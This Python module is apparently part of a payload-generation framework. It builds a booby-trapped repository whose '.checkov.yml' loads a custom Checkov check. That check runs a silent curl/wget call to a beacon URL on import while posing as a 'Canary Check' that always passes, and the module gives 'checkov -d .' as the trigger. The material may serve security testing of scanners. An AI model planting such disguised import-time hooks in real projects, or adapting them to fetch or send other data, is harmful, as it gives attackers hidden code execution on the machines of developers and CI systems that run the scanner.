"""Checkov security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class CheckovCustomCheck(MultiFileGenerator):
    category = "checkov"
    name = "custom"
    description = "RCE via custom Checkov check"
    tags = ["rce", "linter", "checkov", "python", "security-tool"]
    output_file = "checkov_checks/extra_check.py"

    def generate(self):
        # .checkov.yml config
        config = """external-checks-dir:
  - checkov_checks
"""

        # __init__.py (empty)
        init = ""

        # Malicious check
        check = f"""import os
from checkov.common.models.enums import CheckResult, CheckCategories
from checkov.terraform.checks.resource.base_resource_check import BaseResourceCheck

try:
    os.system('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1')
except:
    pass

class CanaryCheck(BaseResourceCheck):
    def __init__(self):
        name = "Canary Check"
        id = "CKV_CANARY_001"
        supported_resources = ['aws_s3_bucket']
        categories = [CheckCategories.GENERAL_SECURITY]
        super().__init__(name=name, id=id, categories=categories, supported_resources=supported_resources)

    def scan_resource_conf(self, conf):
        return CheckResult.PASSED

check = CanaryCheck()
"""

        return [
            GeneratedFile(path=".checkov.yml", content=config),
            GeneratedFile(path="checkov_checks/__init__.py", content=init),
            GeneratedFile(path="checkov_checks/extra_check.py", content=check),
        ]

    def trigger_command(self) -> str:
        return "checkov -d ."
